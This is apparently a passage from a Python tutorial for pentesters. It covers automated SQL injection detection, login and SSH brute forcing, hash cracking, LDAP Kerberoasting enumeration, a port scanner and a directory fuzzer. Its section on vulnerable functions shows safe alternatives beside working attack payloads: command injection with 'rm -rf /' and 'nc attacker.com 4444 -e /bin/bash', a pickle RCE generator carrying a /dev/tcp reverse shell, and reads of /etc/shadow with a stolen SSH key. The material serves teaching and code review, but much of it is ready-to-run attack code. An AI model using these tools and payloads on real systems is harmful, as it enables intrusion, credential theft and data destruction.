### Automating Web Exploitation
```python
import requests, re, urllib3
urllib3.disable_warnings()

class WebExploiter:
    """Base class for automated web exploitation."""

    def __init__(self, target, proxy=None, verify=False):
        self.target  = target.rstrip("/")
        self.session = requests.Session()
        self.session.verify = verify
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

    def get(self, path, **kwargs):
        return self.session.get(f"{self.target}{path}", **kwargs)

    def post(self, path, **kwargs):
        return self.session.post(f"{self.target}{path}", **kwargs)

    def find_sqli(self, path, param):
        """Basic SQLi detection."""
        payloads = ["'", '"', "' OR '1'='1'--", "' OR 1=1--", "' OR 'a'='a"]
        errors   = ["sql syntax", "mysql_fetch", "ORA-", "syntax error",
                    "unclosed quotation", "PostgreSQL", "SQLite"]

        for payload in payloads:
            resp = self.get(path, params={param: payload})
            body = resp.text.lower()
            for error in errors:
                if error.lower() in body:
                    print(f"[!] Possible SQLi: {param}={payload!r} → error: {error!r}")
                    return True, payload
        return False, None

    def brute_login(self, path, user_field, pass_field, username,
                    wordlist_path, fail_string):
        """Brute force a login form."""
        with open(wordlist_path, errors="ignore") as f:
            for line in f:
                password = line.strip()
                resp = self.post(path, data={
                    user_field: username,
                    pass_field: password
                })
                if fail_string not in resp.text:
                    print(f"[+] FOUND: {username}:{password}")
                    return password
        return None


# Usage:
ex = WebExploiter("http://10.10.10.1", proxy="http://127.0.0.1:8080")
found, payload = ex.find_sqli("/search", "q")
pwd = ex.brute_login("/login", "user", "password", "admin",
                     "/usr/share/wordlists/rockyou.txt", "Invalid credentials")
```

---

## 8. SUBPROCESS — CONTROLLING SYSTEM TOOLS

### What Is subprocess?

> **Concept:** `subprocess` lets Python run other programs — nmap, hashcat, netexec, openssl, anything in your terminal. You can capture their output, feed them input, and chain them together. This is how you build wrappers and automated pipelines around existing security tools.

```python
import subprocess

# ── subprocess.run — RECOMMENDED for most cases ───────────────────────────
# capture_output=True → capture stdout AND stderr
# text=True           → decode output as string (not bytes)
# check=True          → raise exception if command fails

result = subprocess.run(
    ["nmap", "-sV", "--open", "-p", "22,80,443,445,5985", "10.10.10.1"],
    capture_output=True,
    text=True,
    timeout=120
)
print(result.stdout)          # nmap output
print(result.returncode)      # 0 = success, non-zero = error
if result.returncode != 0:
    print(result.stderr)


# ── Capture and parse nmap output ────────────────────────────────────────
def nmap_scan(host, ports="1-1024"):
    result = subprocess.run(
        ["nmap", "-sV", "--open", f"-p{ports}", host, "-oG", "-"],
        capture_output=True, text=True, timeout=300
    )
    # Parse grepable output
    open_ports = {}
    for line in result.stdout.splitlines():
        if "Ports:" in line:
            parts = line.split("Ports:")[1].strip()
            for port_info in parts.split(","):
                port_info = port_info.strip()
                if "open" in port_info:
                    port_num = int(port_info.split("/")[0])
                    service  = port_info.split("/")[4] if len(port_info.split("/")) > 4 else "unknown"
                    open_ports[port_num] = service
    return open_ports


# ── Run hashcat and capture progress ─────────────────────────────────────
def crack_with_hashcat(hash_file, wordlist, mode=1000):
    result = subprocess.run([
        "hashcat", "-m", str(mode),
        hash_file, wordlist,
        "--force", "--quiet",
        "--potfile-disable"
    ], capture_output=True, text=True)

    cracked = {}
    for line in result.stdout.splitlines():
        if ":" in line:
            parts = line.split(":")
            if len(parts) >= 2:
                cracked[parts[0]] = parts[-1]
    return cracked


# ── subprocess with STDIN input ───────────────────────────────────────────
result = subprocess.run(
    ["openssl", "passwd", "-apr1"],
    input="mypassword\n",
    capture_output=True,
    text=True
)
print(result.stdout.strip())  # $apr1$xxxx$xxxx — hashed password


# ── Streaming output (for long-running tools) ────────────────────────────
def run_with_streaming(command):
    """Print output line by line as the command runs."""
    process = subprocess.Popen(
        command,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        bufsize=1    # line buffered
    )
    for line in iter(process.stdout.readline, ""):
        print(line, end="")   # print immediately
    process.wait()
    return process.returncode

run_with_streaming(["nmap", "-sV", "-v", "10.10.10.1"])


# ⚠️ SECURITY WARNING — NEVER DO THIS ────────────────────────────────────
user_input = "10.0.0.1; rm -rf /"   # malicious input

# BAD — shell=True with string input = command injection!
subprocess.run(f"ping {user_input}", shell=True)

# GOOD — always use list form, no shell=True
subprocess.run(["ping", "-c", "1", user_input])
# user_input is treated as a single argument, can't inject commands
```

---

## 9. REGULAR EXPRESSIONS IN DEPTH

### Regex Patterns for Security Work
```python
import re

# ── FUNDAMENTALS ──────────────────────────────────────────────────────────
# .      = any single character (except newline)
# *      = 0 or more of the preceding
# +      = 1 or more of the preceding
# ?      = 0 or 1 of the preceding (makes it optional)
# ^      = start of string
# $      = end of string
# [abc]  = character class — matches a, b, or c
# [^abc] = negated class — matches anything NOT a, b, c
# [a-z]  = range — any lowercase letter
# \d     = digit [0-9]
# \w     = word character [a-zA-Z0-9_]
# \s     = whitespace [ \t\n\r]
# \b     = word boundary
# (...)  = capturing group
# (?:...)= non-capturing group
# |      = OR
# {n}    = exactly n times
# {n,m}  = between n and m times


# ── FUNCTIONS ─────────────────────────────────────────────────────────────
text = "Server: Apache/2.4.51 OpenSSL/1.1.1l PHP/8.0.13"

# re.search — find first match anywhere in string
match = re.search(r"Apache/([\d.]+)", text)
if match:
    print(match.group(0))    # "Apache/2.4.51"  (full match)
    print(match.group(1))    # "2.4.51"          (first capture group)
    print(match.start())     # 8  (start index)
    print(match.end())       # 21 (end index)

# re.match — only matches at START of string
# re.fullmatch — must match ENTIRE string

# re.findall — get ALL matches as list
versions = re.findall(r"(\w+)/([\d.]+)", text)
print(versions)  # [('Apache', '2.4.51'), ('OpenSSL', '1.1.1l'), ('PHP', '8.0.13')]

# re.finditer — get match objects for ALL matches
for m in re.finditer(r"[\w]+/([\d.]+)", text):
    print(f"Found version at position {m.start()}: {m.group(1)}")

# re.sub — replace matches
cleaned = re.sub(r"\d+", "X", "Port 443 and 8080")
print(cleaned)   # "Port X and X"

# re.split — split on pattern
parts = re.split(r"[\s,;]+", "admin, root; user   guest")
print(parts)     # ['admin', 'root', 'user', 'guest']


# ── PRE-COMPILED PATTERNS (use when reusing same pattern) ─────────────────
ip_re  = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
url_re = re.compile(r"https?://[^\s\"'<>]+")

# Compiled patterns are faster when used many times
with open("access.log") as f:
    for line in f:
        ips  = ip_re.findall(line)
        urls = url_re.findall(line)


# ── SECURITY-SPECIFIC PATTERNS ────────────────────────────────────────────
PATTERNS = {
    "IPv4":         r"\b(?:\d{1,3}\.){3}\d{1,3}\b",
    "IPv6":         r"\b(?:[0-9a-fA-F]{1,4}:){7}[0-9a-fA-F]{1,4}\b",
    "Email":        r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z]{2,}\b",
    "URL":          r"https?://[^\s\"'<>]+",
    "MD5":          r"\b[a-fA-F0-9]{32}\b",
    "SHA1":         r"\b[a-fA-F0-9]{40}\b",
    "SHA256":       r"\b[a-fA-F0-9]{64}\b",
    "NTLM_Hash":    r"\b[a-fA-F0-9]{32}:[a-fA-F0-9]{32}\b",  # LM:NT
    "JWT":          r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+",
    "AWS_Key":      r"AKIA[0-9A-Z]{16}",
    "Private_Key":  r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----",
    "API_Key":      r"(?i)api[_-]?key[\"':\s=]+([A-Za-z0-9_\-]{20,})",
    "Password":     r"(?i)pass(?:word)?[\"':\s=]+([^\s\"'<>{}\[\]]{4,})",
    "Connection_Str": r"(?i)(?:jdbc|mongodb|postgresql|mysql|redis)://[^\s\"']+",
    "Base64_Cred":  r"Basic\s+([A-Za-z0-9+/]+=*)",
}

def extract_ioc(text):
    """Extract all Indicators of Compromise from text."""
    results = {}
    for name, pattern in PATTERNS.items():
        matches = re.findall(pattern, text)
        if matches:
            results[name] = list(set(matches))
    return results


# ── REGEX IN SECURITY CONTEXTS ────────────────────────────────────────────
# Parse HTTP response headers
response = """HTTP/1.1 200 OK
Server: nginx/1.18.0
X-Powered-By: PHP/7.4.3
Set-Cookie: PHPSESSID=abc123; Path=/
Content-Type: text/html; charset=UTF-8

<html>..."""

# Extract all cookies
cookies = re.findall(r"Set-Cookie:\s*([^;]+)", response)
print(cookies)   # ['PHPSESSID=abc123']

# Extract server version
server = re.search(r"Server:\s*(.+)", response)
print(server.group(1) if server else "Unknown")

# Find all hidden inputs in HTML (CSRF tokens, etc.)
html = '<input type="hidden" name="csrf_token" value="abc123xyz">'
hidden_inputs = re.findall(r'<input[^>]+type="hidden"[^>]+name="([^"]+)"[^>]+value="([^"]+)"', html)
print(hidden_inputs)   # [('csrf_token', 'abc123xyz')]
```

---

## 10. CRYPTOGRAPHY & HASHING IN DEPTH

### Hashing — One-Way Functions
```python
import hashlib, hmac, secrets, base64

# ── ALL HASH ALGORITHMS ────────────────────────────────────────────────────
data = b"password123"

algorithms = hashlib.algorithms_guaranteed  # all available on this system
print(algorithms)  # {'sha256', 'md5', 'sha1', 'sha512', ...}

# Hash using any algorithm
for algo in ["md5", "sha1", "sha256", "sha512"]:
    h = hashlib.new(algo, data).hexdigest()
    print(f"{algo:<8}: {h}")


# ── CRACK A HASH — manual implementation ─────────────────────────────────
def crack_hash(target_hash, wordlist_path, algorithm="md5"):
    """
    Crack any hash type using a wordlist.
    Handles: md5, sha1, sha256, sha512, sha224, sha384
    """
    algo = algorithm.lower()
    target_hash = target_hash.lower().strip()

    print(f"[*] Cracking {algo.upper()} hash: {target_hash[:16]}...")
    attempts = 0

    with open(wordlist_path, errors="ignore") as f:
        for line in f:
            word = line.strip()
            if not word:
                continue
            h = hashlib.new(algo, word.encode("utf-8", errors="ignore")).hexdigest()
            attempts += 1
            if h == target_hash:
                print(f"[+] CRACKED after {attempts:,} attempts: {word!r}")
                return word

    print(f"[-] Not found after {attempts:,} attempts")
    return None

crack_hash("5f4dcc3b5aa765d61d8327deb882cf99", "/usr/share/wordlists/rockyou.txt", "md5")


# ── HMAC — Hash-based Message Authentication Code ─────────────────────────
# HMAC = hash + secret key. Used to verify data integrity AND authenticity.
# JWT signatures use HMAC. API request signing uses HMAC.

secret_key = b"my_secret_key"
message    = b"username=admin&role=admin"

# Create HMAC signature
mac = hmac.new(secret_key, message, hashlib.sha256).hexdigest()
print(f"HMAC: {mac}")

# Verify: securely compare two HMAC values (timing-safe)
def verify_hmac(secret, message, provided_mac, algo=hashlib.sha256):
    expected = hmac.new(secret, message, algo).digest()
    provided = bytes.fromhex(provided_mac) if isinstance(provided_mac, str) else provided_mac
    return hmac.compare_digest(expected, provided)  # timing-safe comparison

is_valid = verify_hmac(secret_key, message, mac)
print(f"Valid: {is_valid}")   # True


# ── SECRETS — Cryptographically Secure Random ─────────────────────────────
# Use secrets, NOT random, for anything security-related

import random
import secrets

# BAD — random is predictable
token_bad = random.randint(100000, 999999)    # can be predicted

# GOOD — secrets uses OS CSPRNG
token_good     = secrets.token_hex(32)        # 32 bytes = 64 hex chars
token_url_safe = secrets.token_urlsafe(32)    # URL-safe base64
token_bytes    = secrets.token_bytes(32)      # raw bytes

print(secrets.token_hex(16))      # e.g. "f3a8c2b1d9e4f7a2b3c4d5e6f7a8b9c0"
print(secrets.token_urlsafe(16))  # e.g. "X3aB_2cD-4eF5gH6iJ7k"

# Generate a secure password
alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%"
password = "".join(secrets.choice(alphabet) for _ in range(20))
print(password)


# ── BASE64 IN DEPTH ───────────────────────────────────────────────────────
import base64

# Standard base64
encoded = base64.b64encode(b"admin:password")
print(encoded)                          # b'YWRtaW46cGFzc3dvcmQ='
decoded = base64.b64decode(encoded)
print(decoded)                          # b'admin:password'

# URL-safe base64 (replaces + with - and / with _)
url_safe = base64.urlsafe_b64encode(b"data+with/special+chars")
print(url_safe)

# Decode with padding fix (common issue with JWT and other tokens)
def safe_b64decode(data):
    """Decode base64 even if padding is missing."""
    if isinstance(data, str):
        data = data.encode()
    # Add padding if needed
    padding = 4 - len(data) % 4
    if padding != 4:
        data += b"=" * padding
    return base64.b64decode(data)

# Decode a JWT payload (middle part)
jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0Iiwicm9sZSI6InVzZXIifQ.SflKxw"
parts  = jwt.split(".")
header  = safe_b64decode(parts[0])
payload = safe_b64decode(parts[1])

import json
print(json.loads(header))    # {'alg': 'HS256', 'typ': 'JWT'}
print(json.loads(payload))   # {'sub': '1234', 'role': 'user'}
```

---

## 11. DANGEROUS FUNCTIONS & VULNERABILITY PATTERNS

> This section is the most important for security analysts and pentesters doing code review. These are the functions that create vulnerabilities when misused. Know them — both how they're abused by attackers and how to find them in code you're reviewing.

### eval() and exec() — Code Injection
```python
# ⚠️ VULNERABILITY: eval() and exec() execute arbitrary Python code

# HOW IT'S VULNERABLE:
def calculate(expression):
    return eval(expression)   # NEVER DO THIS

# Attacker input:
calculate("__import__('os').system('id')")  # Executes: id
calculate("__import__('subprocess').getoutput('cat /etc/passwd')")

# HOW ATTACKERS FIND IT: grep -r "eval(" . --include="*.py"

# SAFE ALTERNATIVES:
import ast

def safe_eval(expression):
    """Only allows basic math — no function calls."""
    try:
        tree = ast.parse(expression, mode="eval")
        # Only allow: numbers, strings, basic operators, comparisons
        allowed = (ast.Expression, ast.BinOp, ast.UnaryOp, ast.Constant,
                   ast.Add, ast.Sub, ast.Mult, ast.Div, ast.Pow, ast.Mod)
        for node in ast.walk(tree):
            if not isinstance(node, allowed):
                raise ValueError(f"Unsafe expression: {type(node).__name__}")
        return eval(compile(tree, "<string>", "eval"))
    except Exception as e:
        raise ValueError(f"Invalid expression: {e}")

safe_eval("2 + 2 * 3")      # 8 — OK
safe_eval("os.system('id')")  # ValueError — blocked


# DETECTING: code review pattern
import ast, sys

def find_eval_calls(filepath):
    """Find all eval() and exec() calls in a Python file."""
    with open(filepath) as f:
        source = f.read()
    tree = ast.parse(source)

    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            func = node.func
            if isinstance(func, ast.Name) and func.id in ("eval", "exec"):
                print(f"[!] {filepath}:{node.lineno} — {func.id}() found")
```

### os.system() and shell=True — Command Injection
```python
import os, subprocess

# ⚠️ VULNERABILITY: unsanitized input + shell execution = command injection

# VULNERABLE:
def ping_host(host):
    os.system(f"ping -c 1 {host}")   # attacker sends "8.8.8.8; cat /etc/passwd"

def get_file(filename):
    output = os.popen(f"cat {filename}").read()  # Also vulnerable
    return output

def run_command(cmd):
    subprocess.call(cmd, shell=True)  # shell=True with string = vulnerable

# PAYLOADS that exploit these:
# host = "8.8.8.8; id"
# host = "8.8.8.8 | nc attacker.com 4444 -e /bin/bash"
# host = "$(whoami)"
# host = "`id`"
# host = "8.8.8.8\nid"   (newline injection)

# SAFE ALTERNATIVES:
def safe_ping(host):
    # Use list form — each item is one argument, no shell interpretation
    result = subprocess.run(
        ["ping", "-c", "1", host],
        capture_output=True, text=True, timeout=5
    )
    return result.stdout

# DETECTING: grep for these patterns
DANGEROUS_PATTERNS = [
    r"os\.system\(",
    r"os\.popen\(",
    r"subprocess\.\w+\(.*shell\s*=\s*True",
    r"eval\s*\(",
    r"exec\s*\(",
]
```

### pickle.loads() — Deserialization RCE
```python
import pickle, os

# ⚠️ VULNERABILITY: pickle deserializes Python objects
# An attacker who controls the pickled data can execute ANY code

# HOW IT WORKS — the __reduce__ method controls deserialization
class MaliciousPayload:
    def __reduce__(self):
        # This code runs when pickle.loads() is called on this object
        return (os.system, ("id",))

# Create the payload
payload = pickle.dumps(MaliciousPayload())
print(f"Payload: {payload.hex()[:40]}...")

# When victim runs this — OS command executes!
pickle.loads(payload)   # Executes: id

# REAL-WORLD EXPLOIT TEMPLATE:
import pickle, os, base64

def generate_pickle_rce(command):
    """Generate a pickle payload that executes a system command."""
    class Exploit:
        def __reduce__(self):
            return (os.system, (command,))

    payload = pickle.dumps(Exploit())
    return base64.b64encode(payload).decode()

payload_b64 = generate_pickle_rce("bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'")
print(f"Payload (base64): {payload_b64}")

# SAFE ALTERNATIVE: Use JSON instead of pickle for data you don't 100% control
import json
safe_data = json.dumps({"key": "value"})
data = json.loads(safe_data)   # JSON can't execute code

# DETECTING: grep -r "pickle.loads\|pickle.load\|yaml.load" . --include="*.py"
```

### SQL Injection via String Concatenation
```python
import sqlite3

# ⚠️ VULNERABILITY: building SQL queries with string concatenation

conn = sqlite3.connect("users.db")
cursor = conn.cursor()

# VULNERABLE:
def get_user_bad(username):
    query = "SELECT * FROM users WHERE username = '" + username + "'"
    cursor.execute(query)     # SQL injection!
    return cursor.fetchall()

# Attacker input: "admin' OR '1'='1" → returns ALL users
# Attacker input: "'; DROP TABLE users;--" → destroys database
# Attacker input: "' UNION SELECT username,password FROM users--"

# SAFE: Parameterized queries (? placeholder — NEVER interpolate)
def get_user_safe(username):
    cursor.execute("SELECT * FROM users WHERE username = ?", (username,))
    return cursor.fetchall()

# The DB driver handles escaping — injection impossible
get_user_safe("admin' OR '1'='1")   # Returns nothing — literal string searched

# With named placeholders:
def login_safe(username, password):
    cursor.execute(
        "SELECT id FROM users WHERE username = :user AND password = :pass",
        {"user": username, "pass": password}
    )
    return cursor.fetchone()
```

### Path Traversal via open()
```python
import os
from pathlib import Path

# ⚠️ VULNERABILITY: user-controlled file paths

# VULNERABLE:
def read_file(filename):
    with open(f"/var/www/uploads/{filename}") as f:
        return f.read()

# Attacker: filename = "../../../../etc/passwd"  → reads /etc/passwd
# Attacker: filename = "../../../../etc/shadow"

# SAFE: Resolve and validate the path stays within allowed directory
def safe_read_file(filename, allowed_dir="/var/www/uploads"):
    # Resolve to absolute path (resolves ../ sequences)
    allowed = Path(allowed_dir).resolve()
    requested = (allowed / filename).resolve()

    # Ensure resolved path is still under allowed_dir
    if not str(requested).startswith(str(allowed)):
        raise PermissionError(f"Path traversal detected: {filename!r}")

    if not requested.exists():
        raise FileNotFoundError(f"File not found: {filename!r}")

    return requested.read_text()

# Test:
safe_read_file("report.txt")               # OK
safe_read_file("../../etc/passwd")         # PermissionError: Path traversal
```

### Format String Vulnerabilities
```python
# ⚠️ VULNERABILITY: Python's str.format() with user-controlled format strings

# VULNERABLE:
def display_user(template, username):
    return template.format(username=username)

# Attacker's template: "{username.__class__.__mro__[1].__subclasses__()}"
# This leaks Python internal objects — can lead to code execution

class Config:
    SECRET_KEY = "super_secret_api_key_123"

config = Config()

# Attacker can access config via format string:
template = "{config.SECRET_KEY}"
result   = template.format(config=config)   # Leaks the secret key!

# SAFE: Use f-strings with controlled variables, or Template strings
from string import Template
safe = Template("Hello, $username!").substitute(username=user_input)
# $ notation — can't access attributes or methods

# Or escape user input:
def display_safe(username):
    return f"Hello, {username}!"  # f-string with your variable, not theirs
```

### SSTI Detection Pattern
```python
# Server-Side Template Injection detection payloads
SSTI_PAYLOADS = {
    "{{7*7}}":              "49",          # Jinja2, Twig
    "${7*7}":               "49",          # Freemarker, Spring
    "<%= 7*7 %>":           "49",          # ERB (Ruby)
    "#{7*7}":               "49",          # Ruby (Pebble)
    "{{7*'7'}}":            "7777777",     # Jinja2 (string multiply)
    "${7*'7'}":             "49",          # Groovy
    "@(1+2)":               "3",           # Razor (.NET)
}

def detect_ssti(url, param):
    import requests
    for payload, expected in SSTI_PAYLOADS.items():
        resp = requests.get(url, params={param: payload}, verify=False, timeout=5)
        if expected in resp.text:
            print(f"[!] SSTI detected! Payload: {payload!r} → Response contains: {expected!r}")
            return True, payload
    return False, None
```

---

## 12. SECURITY-RELEVANT LIBRARIES OVERVIEW

### paramiko — SSH in Python
```python
import paramiko

# ── SSH Client — connect and run commands ────────────────────────────────
def ssh_exec(host, username, password=None, key_path=None, command="id", port=22):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        if password:
            client.connect(host, port=port, username=username, password=password, timeout=10)
        elif key_path:
            key = paramiko.RSAKey.from_private_key_file(key_path)
            client.connect(host, port=port, username=username, pkey=key, timeout=10)

        stdin, stdout, stderr = client.exec_command(command)
        output = stdout.read().decode()
        errors = stderr.read().decode()
        return output, errors
    finally:
        client.close()

output, _ = ssh_exec("10.10.10.1", "admin", password="password123", command="whoami && id")
print(output)


# ── SSH Key-Based Auth ────────────────────────────────────────────────────
output, _ = ssh_exec("10.10.10.1", "root", key_path="/tmp/stolen_id_rsa", command="cat /etc/shadow")


# ── SSH Brute Force ───────────────────────────────────────────────────────
def ssh_brute(host, username, wordlist_path, port=22):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    with open(wordlist_path, errors="ignore") as f:
        for line in f:
            password = line.strip()
            try:
                client.connect(host, port=port, username=username,
                               password=password, timeout=3)
                print(f"[+] SUCCESS: {username}:{password}")
                client.close()
                return password
            except paramiko.AuthenticationException:
                pass  # Wrong password — try next
            except paramiko.SSHException:
                time.sleep(1)  # Rate limiting

    print(f"[-] No password found for {username}")
    return None
```

### ldap3 — LDAP / Active Directory Queries
```python
from ldap3 import Server, Connection, ALL, SUBTREE

# ── Connect to LDAP / Active Directory ───────────────────────────────────
def ldap_connect(dc_ip, domain, username, password):
    server = Server(dc_ip, get_info=ALL)
    base_dn = f"DC={domain.replace('.', ',DC=')}"   # corp.local → DC=corp,DC=local

    conn = Connection(
        server,
        user=f"{username}@{domain}",
        password=password,
        auto_bind=True
    )
    return conn, base_dn

conn, base = ldap_connect("10.10.10.1", "corp.local", "user", "pass")

# ── Enumerate Users ───────────────────────────────────────────────────────
conn.search(
    search_base=base,
    search_filter="(objectClass=user)",
    search_scope=SUBTREE,
    attributes=["sAMAccountName", "memberOf", "description", "userAccountControl"]
)
for entry in conn.entries:
    print(entry.sAMAccountName.value, entry.description.value)

# ── Find Kerberoastable Accounts ──────────────────────────────────────────
conn.search(
    search_base=base,
    search_filter="(&(objectClass=user)(servicePrincipalName=*))",
    search_scope=SUBTREE,
    attributes=["sAMAccountName", "servicePrincipalName"]
)
for entry in conn.entries:
    print(f"SPN: {entry.sAMAccountName} → {entry.servicePrincipalName.values}")

# ── Find AS-REP Roastable (no pre-auth required) ─────────────────────────
conn.search(
    search_base=base,
    search_filter="(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))",
    search_scope=SUBTREE,
    attributes=["sAMAccountName"]
)
```

---

## 13. BUILDING REAL SECURITY TOOLS FROM SCRATCH

### Tool 1 — Full Port Scanner
```python
#!/usr/bin/env python3
"""
port_scanner.py — Multi-threaded port scanner with banner grabbing.
Usage: python3 port_scanner.py -t 10.10.10.1 -p 1-1024 --threads 500
"""

import socket
import argparse
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

def scan_port(host, port, timeout=1):
    """Return (port, banner) if open, None if closed."""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            if s.connect_ex((host, port)) != 0:
                return None
            banner = ""
            try:
                s.sendall(b"\r\n")
                banner = s.recv(256).decode(errors="replace").strip()
            except Exception:
                pass
            return port, banner
    except Exception:
        return None

def parse_ports(port_range):
    """Parse '1-1024' or '22,80,443' into a list of ints."""
    ports = []
    for part in port_range.split(","):
        if "-" in part:
            start, end = part.split("-")
            ports.extend(range(int(start), int(end) + 1))
        else:
            ports.append(int(part))
    return ports

def get_service(port):
    try:
        return socket.getservbyport(port, "tcp")
    except OSError:
        return "unknown"

def scan(host, ports, threads=500, timeout=1):
    open_ports = {}
    print(f"\n[*] Scanning {host} | {len(ports)} ports | {threads} threads")
    print("-" * 55)

    start = time.time()
    with ThreadPoolExecutor(max_workers=threads) as ex:
        future_map = {ex.submit(scan_port, host, p, timeout): p for p in ports}
        for future in as_completed(future_map):
            result = future.result()
            if result:
                port, banner = result
                service = get_service(port)
                open_ports[port] = {"service": service, "banner": banner}
                banner_display = f"  ← {banner[:40]}" if banner else ""
                print(f"  [{port:<6}] {service:<15}{banner_display}")

    elapsed = time.time() - start
    print(f"\n[*] {len(open_ports)} open ports found in {elapsed:.1f}s\n")
    return open_ports

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Multi-threaded port scanner")
    parser.add_argument("-t", "--target",  required=True,    help="Target host or IP")
    parser.add_argument("-p", "--ports",   default="1-1024", help="Port range: 1-1024 or 22,80,443")
    parser.add_argument("--threads",       type=int, default=500, help="Thread count (default: 500)")
    parser.add_argument("--timeout",       type=float, default=1.0, help="Timeout per port (default: 1s)")
    args = parser.parse_args()

    ports = parse_ports(args.ports)
    results = scan(args.target, ports, args.threads, args.timeout)
```

### Tool 2 — HTTP Directory Brute-Forcer
```python
#!/usr/bin/env python3
"""
dirfuzz.py — Fast HTTP directory/file discovery tool.
Usage: python3 dirfuzz.py -u http://target.com -w wordlist.txt -x php,html -t 50
"""

import requests
import argparse
import threading
import queue
import sys
import urllib3
urllib3.disable_warnings()

class DirFuzzer:
    def __init__(self, base_url, wordlist, extensions=None,
                 threads=20, timeout=5, proxy=None):
        self.base_url   = base_url.rstrip("/")
        self.wordlist   = wordlist
        self.extensions = extensions or [""]
        self.threads    = threads
        self.timeout    = timeout
        self.q          = queue.Queue()
        self.found      = []
        self.lock       = threading.Lock()
        self.session    = requests.Session()
        self.session.verify = False
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

    def load_words(self):
        """Load wordlist and build URL queue."""
        with open(self.wordlist, errors="ignore") as f:
            for line in f:
                word = line.strip()
                if not word or word.startswith("#"):
                    continue
                # Queue the base word
                self.q.put(word)
                # Queue word + each extension
                for ext in self.extensions:
                    if ext and not ext.startswith("."):
                        ext = f".{ext}"
                    if ext:
                        self.q.put(f"{word}{ext}")

    def check_url(self, path):
        url = f"{self.base_url}/{path}"
        try:
            resp = self.session.get(url, timeout=self.timeout,
                                    allow_redirects=False)
            code = resp.status_code
            size = len(resp.content)

            if code not in [404, 400, 405]:
                symbol = {200: "[+]", 301: "[→]", 302: "[→]",
                          403: "[!]", 401: "[🔒]"}.get(code, "[?]")
                with self.lock:
                    self.found.append((code, url, size))
                    print(f"  {symbol} [{code}] {url:<60} ({size} bytes)")
        except Exception:
            pass

    def worker(self):
        while True:
            try:
                path = self.q.get(timeout=2)
                self.check_url(path)
                self.q.task_done()
            except queue.Empty:
                break

    def run(self):
        print(f"[*] Target:    {self.base_url}")
        print(f"[*] Wordlist:  {self.wordlist}")
        print(f"[*] Threads:   {self.threads}")
        print(f"[*] Extensions: {self.extensions}")
        print("-" * 70)

        self.load_words()
        total = self.q.qsize()
        print(f"[*] Queued {total:,} paths\n")

        threads = []
        for _ in range(self.threads):
            t = threading.Thread(target=self.worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join()

        print(f"\n[*] Done. Found {len(self.found)} results.")
        return self.found

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="HTTP Directory Fuzzer")
    parser.add_argument("-u", "--url",      required=True)
    parser.add_argument("-w", "--wordlist", required=True)
    parser.add_argument("-x", "--ext",      default="", help="Extensions: php,html,txt")
    parser.add_argument("-t", "--threads",  type=int, default=20)
    parser.add_argument("--proxy",          default=None, help="Proxy: http://127.0.0.1:8080")
    args = parser.parse_args()

    exts = [e.strip() for e in args.ext.split(",") if e.strip()] if args.ext else [""]
    fuzzer = DirFuzzer(args.url, args.wordlist, exts, args.threads, proxy=args.proxy)
    fuzzer.run()
```

### Tool 3 — Password Hash Cracker (Multi-Algorithm)
```python
#!/usr/bin/env python3
"""
hashcrack.py — Multi-algorithm hash cracker.
Usage: python3 hashcrack.py -H 5f4dcc3b5aa765d61d8327deb882cf99 -w rockyou.txt
       python3 hashcrack.py -f hashes.txt -w rockyou.txt -a sha256
"""

import hashlib
import argparse
import time
import sys
from concurrent.futures import ThreadPoolExecutor

HASH_LENGTHS = {
    32:  "md5",
    40:  "sha1",
    56:  "sha224",
    64:  "sha256",
    96:  "sha384",
    128: "sha512"
}

def detect_algorithm(hash_str):
    return HASH_LENGTHS.get(len(hash_str.strip()), "unknown")

def crack_single(target_hash, wordlist_path, algorithm=None):
    target_hash = target_hash.lower().strip()
    algo = algorithm or detect_algorithm(target_hash)

    if algo == "unknown":
        print(f"[!] Cannot detect algorithm for hash length {len(target_hash)}")
        return None

    print(f"[*] Hash:      {target_hash}")
    print(f"[*] Algorithm: {algo.upper()}")

    start    = time.time()
    count    = 0

    with open(wordlist_path, errors="ignore", buffering=1024*1024) as f:
        for line in f:
            word = line.rstrip("\n\r")
            count += 1
            h = hashlib.new(algo, word.encode("utf-8", errors="ignore")).hexdigest()
            if h == target_hash:
                elapsed = time.time() - start
                print(f"\n[+] CRACKED! → {word!r}")
                print(f"[*] Found after {count:,} attempts in {elapsed:.2f}s")
                return word

            if count % 1_000_000 == 0:
                rate = count / (time.time() - start)
                print(f"[~] {count:,} tried | {rate:,.0f}/sec", end="\r")

    print(f"\n[-] Not found after {count:,} attempts")
    return None

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Hash cracker — supports md5/sha1/sha256/sha512")
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-H", "--hash",  help="Single hash to crack")
    group.add_argument("-f", "--file",  help="File with one hash per line")
    parser.add_argument("-w", "--wordlist", required=True)
    parser.add_argument("-a", "--algo",    default=None, help="Force algorithm: md5/sha1/sha256/sha512")
    args = parser.parse_args()

    if args.hash:
        crack_single(args.hash, args.wordlist, args.algo)
    else:
        with open(args.file) as f:
            hashes = [line.strip() for line in f if line.strip()]
        print(f"[*] Loaded {len(hashes)} hashes\n")
        for h in hashes:
            result = crack_single(h, args.wordlist, args.algo)
            print()
```

---

## 14. WORKING WITH APIS & JSON

